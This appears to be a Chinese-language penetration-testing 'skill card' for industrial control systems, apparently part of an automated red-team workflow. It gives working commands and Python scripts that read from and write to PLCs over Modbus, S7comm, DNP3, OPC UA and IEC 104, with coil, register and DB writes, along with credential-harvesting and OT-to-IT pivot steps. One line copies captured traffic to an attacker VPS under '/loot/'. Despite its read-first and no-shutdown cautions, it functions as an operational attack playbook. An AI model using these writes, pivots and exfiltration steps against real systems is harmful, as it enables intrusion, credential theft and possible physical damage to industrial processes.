---
name: ot-ics
description: >-
  工控 / OT 网段出现在范围内时用。触发：502（Modbus）、102（S7comm）、20000（DNP3）、4840（OPC UA）、
  2404（IEC 104）、44818（EtherNet/IP）、47808（BACnet）、34962-34964（Profinet）开放，
  或 `sysDescr` / 页面标题出现 SCADA、PLC、RTU、HMI、Historian、组态王、WinCC。
  产出：设备身份与固件、过程值只读快照、协议写入能力的证据、影响分级结论。
group: nonweb
chain_stage: ③ 边界突破·OT 面
absorbed:
  - OT-ICS-OPS §1 侦察 / §2 协议读写 / §5 影响评估 / §7 检测
  - ot-ics 卡与 ot-ics-attack
  - Purdue 模型分层、Zeek 解析与镜像流量优先原则
version: 1.0.0
---

# OT / ICS（只读优先的协议读写、扫描禁忌、影响分级）

## 一、触发信号
- 协议端口：502（Modbus TCP）、102（S7comm）、20000（DNP3）、4840（OPC UA）、2404（IEC 60870-5-104）、44818（EtherNet/IP）、47808/udp（BACnet）、34962-34964（Profinet）、4840 的 `/discovery`。
- 报文层：抓包出现 MBAP 头（`00 01 00 00 00 06 01 03 ...`）、S7 的 `03 00 00 xx`、DNP3 的 `05 64`、ENIP 的 `ENIP` 命令字。
- 应用层：HMI 的 Web 面板（`/WebVisu/`、`/visu/`、组态王/力控/亚控登录页）、Historian 的查询接口、SCADA 的 8080/8081。
- 网络位置：设备在独立 VLAN、网关是工业防火墙、MAC OUI 命中西门子 `00:0E:8C` / 施耐德 `00:80:F4` / 罗克韦尔 `00:00:BC`。
- 旁证：`tcpdump` 看到周期性短连接（轮询周期 100 ms–5 s），这是 PLC 被 HMI 轮询的典型节律。
## 二、判据
| 级别 | 判定 | 门槛 |
|---|---|---|
| `confirmed` | 只读拿到过程值（寄存器/点表/标签）**且** 设备身份可钉（厂商+型号+固件） | 两项齐：数值快照 + 身份字符串 |
| `unverified` | 端口与协议指纹确认，读请求超时或被拒（会话表满、需 unit id、需 STARTDT） | 有协议无数据 |
| `hint` | 只命中端口开放或 HMI 登录页，协议层没打通 | 记"疑似 OT 资产" |
| `false-positive` | 502 是普通 TCP 服务（回 ISO 或 HTTP banner）、4840 是别的服务、HMI 页面是互联网镜像站 | 协议魔数对不上即判假 |

硬门槛：**L2 判据是"读到进程值"，不是"端口开着"**。写操作单独记账，且必须写明写的是哪个点、写到什么值、现场有无联锁。
## 三、命令
### 3.1 侦察顺序：先被动，再单发探测，最后才多点
```bash
# ① 被动优先：镜像口上抓 60 秒，直接把在跑的协议列出来
sudo tcpdump -ni <IFACE> -s0 -w ot.pcap 'port 502 or port 102 or port 20000 or port 4840 or port 44818 or port 47808'
tshark -r ot.pcap -q -z io,phs | head -20
zeek -r ot.pcap /opt/zeek/share/zeek/site/local.zeek     # 自动出 modbus/dnp3/s7comm/enip 日志
scp ot.pcap <VPS>:/loot/ot-<CASE>.pcap                   # 证据回传（OT 段无出网时经跳板机）
# ② 单发探测：一次一个包，不扫段
nmap -Pn -sT -p502,102,20000,4840,2404,44818 --max-retries 1 --host-timeout 30s <TARGET>
nmap -Pn -p102 --script s7-info --script-args='s7-info.rack=0,s7-info.slot=1' <TARGET>
nmap -Pn -p502 --script modbus-discover <TARGET>
nmap -Pn -p47808 --script bacnet-info <TARGET>
```
**扫描禁忌**（每一条都是现场事故）：不扫段——一段 /24 的并发连接能把 PLC 连接表打满、HMI 掉线；不用 `-sS` 半开扫描——半开连接要等超时才释放，PLC 侧看到的是"卡死"；不跑 `--script=*` 通配——部分 NSE 脚本会下发写命令；不用高强度 `-sV`——版本探测连发多包，等同小流量泛洪；设备只允许单发、限速、一次只看一个端口。
### 3.2 只读优先：六个协议各一条最小读
```python
# Modbus TCP 502（pymodbus 3.x；2.x 把 slave= 换成 unit=）
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient('<TARGET>', port=502, timeout=3); c.connect()
print('HR0-7 :', c.read_holding_registers(0, 8, slave=1).registers)
print('IR0-7 :', c.read_input_registers(0, 8, slave=1).registers)
print('CO0-15:', c.read_coils(0, 16, slave=1).bits)
c.close()
```
```bash
# Modbus 命令行（更省事，mbtget 一条就够）
mbtget -a 1 -r 0 -n 8 -p 502 <TARGET>          # FC3 读 8 个保持寄存器
mbtget -f 1 -a 1 -r 0 -n 16 -p 502 <TARGET>    # FC1 读线圈
modpoll -m tcp -a 1 -r 1 -c 8 -t 4 -1 <TARGET> # 保持寄存器（4xxxx 语义）
```
```python
# S7comm 102（S7-300 常用 rack0/slot2，S7-1200/1500 用 rack0/slot1）
import snap7
from snap7.util import get_real, get_int, get_bool
cli = snap7.client.Client(); cli.connect('<TARGET>', 0, 1)
print(cli.get_cpu_info())          # Module type / Serial / AS name
print(cli.get_cpu_state())         # S7CpuStatusRun / Stop
raw = cli.db_read(1, 0, 16)
print('DB1.0 real:', get_real(raw, 0), 'int:', get_int(raw, 4), 'bit3:', get_bool(raw, 8, 3))
print(cli.read_area(snap7.types.Areas.MK, 0, 0, 4).hex())   # M 区
cli.disconnect()
```
```bash
# DNP3 20000：点表测绘（只读 Class 0/1/2/3）
dnp3map --host <TARGET> --port 20000 --master-address 1 --outstation-address 10 \
  --start 0 --stop 31 --binary --analog --counter -o dnp3_points.json
jq '.points | length' dnp3_points.json
```
```python
# OPC UA 4840：匿名连接 + 节点浏览
from asyncua import Client
async def main():
    async with Client("opc.tcp://<TARGET>:4840") as c:
        print("endpoints:", [e.EndpointUrl for e in await c.connect_and_get_server_endpoints()] if False else "ok")
        root = c.nodes.objects
        for child in await root.get_children():
            print(child, (await child.read_browse_name()).Name)
        print(await c.nodes.server.get_build_info())
import asyncio; asyncio.run(main())
```
```bash
# IEC 60870-5-104 2404：必须先 STARTDT，再总召唤，否则永远"无响应"
python3 - <<'PY'
import socket
s = socket.create_connection(("<TARGET>", 2404), timeout=5)
s.sendall(bytes.fromhex("680407000000"))              # STARTDT act
print("startdt:", s.recv(64).hex())
s.sendall(bytes.fromhex("680E0000000014030001000100000000"))   # 总召唤 C_IC_NA_1
print("interrogation:", s.recv(256).hex())
PY
```
```bash
# EtherNet/IP 44818：列标识（List Identity）
python3 -c "
import socket,struct
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.settimeout(4)
s.sendto(b'\x63\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00',('<TARGET>',44818))
d,_=s.recvfrom(2048); print(d[:80].hex())
"
```
### 3.3 写操作（只在能写清点表、且有回读验证时做）
```bash
# Modbus 单线圈与单寄存器（写完必须回读）
mbtget -f 5 -w 1 -a 1 -r 5 -p 502 <TARGET>     # 线圈 5 = ON
mbtget -f 1 -a 1 -r 0 -n 16 -p 502 <TARGET>     # 回读第 5 位应为 1
mbtget -f 6 -w 1234 -a 1 -r 100 -p 502 <TARGET>
mbtget -f 3 -a 1 -r 100 -n 1 -p 502 <TARGET>    # 回读确认
```
```python
# S7 DB 写（一次一个值，不批量）
import snap7
from snap7.util import set_int
cli = snap7.client.Client(); cli.connect('<TARGET>', 0, 1)
buf = bytearray(2); set_int(buf, 0, 450); cli.db_write(1, 10, buf)
print(cli.db_read(1, 10, 2).hex())     # 回读
```
```python
# DNP3 DirectOperate（不 select 直接遥控，CROB index 0）
# 帧构造见 OT-ICS-OPS §2.2；发出后必须收到 CROB status=0x00
```
**停机类命令（`cli.plc_stop()`、`plc_cold_start()`、DNP3 的 LATCH_ON 到关键点）只做影响推演，不做实机执行**——这条是工程口径：写联锁点会直接改变现场物理状态，取证价值远小于风险。
### 3.4 影响分级（每次 OT 成果都要标一档）
| 档 | 动作 | 现场可能后果 | 取证要求 |
|---|---|---|---|
| G1 识别 | 设备身份、固件、协议、HMI 版本 | 无 | 身份字符串原文 |
| G2 只读过程值 | 读寄存器/点表/标签/事件 | 无（仅占用一个会话） | 数值快照 + 时间戳 |
| G3 单点非关键写 | 写一个不参与联锁的点并回读 | 该点动作（灯、非关键阀门） | 写入前值 + 写入值 + 回读值 |
| G4 关键写 / 停机 | 写联锁点、STOP、冷启动 | 产线停机或物理事故 | 不实机执行，只出推演表 |

会话占用也要记：老 PLC 的连接表常常只有 8–32 个槽位，我们的每次 connect 都占一个，扫完不释放会让 HMI 掉线。
### 3.5 从 OT 回到 IT（跳板方向）
```bash
# 工程站/Historian 常是双网卡：一块在 L2 跟 PLC 说话，一块在 L3 跟 IT 说话
# 拿到工程站后看路由与网卡
ip -4 a; ip route; route print
# HMI 上的 Windows 凭据 → 回 IT 域
cmdkey /list ; reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 设备身份与固件 | 查该固件的已知漏洞与默认口令 | `product-cve-packs`、本卡 §3.2 |
| HMI / 工程站的 Windows 主机 | 主机后渗透、找域凭据 | `host-post-exploit`、`ad-domain-dominance` |
| 双网卡工程站 | 打通 IT↔OT，做隧道 | `tunnel-c2` |
| OT 网段全景（Purdue 0–2 层） | 把 OT 侧资产整体测绘入库 | `internal-pivot-scan`、`asset-correlation` |
| 固件文件 | 解包找硬编码凭据与私钥 | `hardware-firmware` 等价卡 |
| 无线/射频类仪表 | 走射频读取 | `wireless-rf` |
## 五、常见假阴性（这几条最容易判成"读不到/没协议"）
1. **Modbus 端口开但读超时**：多半是 unit id 不对（串口网关后面挂了多个从站），把 `slave` 依次试 1、0、255，再试 `read_input_registers` 而不是保持寄存器。
2. **pymodbus 版本 API 差异**：3.x 用 `slave=`，2.x 用 `unit=`，传错直接 `TypeError`，看起来像"设备不回"。
3. **S7 连不上就判"没开 S7"**：先确认 rack/slot（S7-300 常见 0/2，S7-1200/1500 是 0/1），再确认 PLC 是否限制了 PUT/GET 通信（TIA 里勾掉后读 DB 必失败，但 `get_cpu_info` 仍可通）。
4. **`-sT` 也占连接表**：connect 扫描同样消耗 PLC 会话，扫一段 C 段能直接把 HMI 挤掉线，误判成"设备不稳定"。OT 侧一律单发、限速、不进循环。
5. **IEC 104 不发 STARTDT 就等总召唤**：104 是面向连接的，必须先 `STARTDT act` 收到 `STARTDT con`，否则任何召唤都无响应。
6. **OPC UA 匿名被禁就放弃**：先取 endpoints（`/discovery` 或 `opc.tcp://host:4840` 的 GetEndpoints），很多服务端允许 `SecurityPolicy None` + 匿名，只是默认端点要求签名。
7. **BACnet 只打 TCP**：47808 是 UDP，`nmap -sT` 一定看不到，必须 `-sU` 且用 `bacnet-info` 脚本。
## 六、清理与留痕
- 会话收尾：所有客户端 `disconnect()` / `close()`，确认 PLC 连接表回落到基线（有 HMI 时对比 HMI 日志的掉线时刻）。
- 写操作回滚：G3 档必须把写入点改回原值并回读，记录"原值→写入值→回滚值"三列。
- 不留文件：OT 设备与工程站上不放任何工具，全部从跳板机或内存执行。
- 断电类动作：不做；若客户要求做，单独出作业票，不进演练记录。
- 留痕四件套：设备身份原文（`sysDescr`/`get_cpu_info`）、读到的数值快照（含时间戳）、影响档位（G1–G4）、会话占用情况。落 `runs/ot-<host>.md`，并附抓包文件路径。
## 七、与相邻卡的分工
本卡只做"OT 协议层与影响分级"，不做固件逆向、不做硬件调试口。固件解包与串口/JTAG 交 `hardware-firmware`；工控无线（WirelessHART、LoRa 仪表）交 `wireless-rf`；HMI 若是常规 Web 应用漏洞（SQLi、上传、未授权接口）回主链 Web 专卡；从 OT 跳到 IT 之后的域与主机面交 `ad-domain-dominance` 与 `host-post-exploit`；OT 网段整体测绘交 `internal-pivot-scan`。
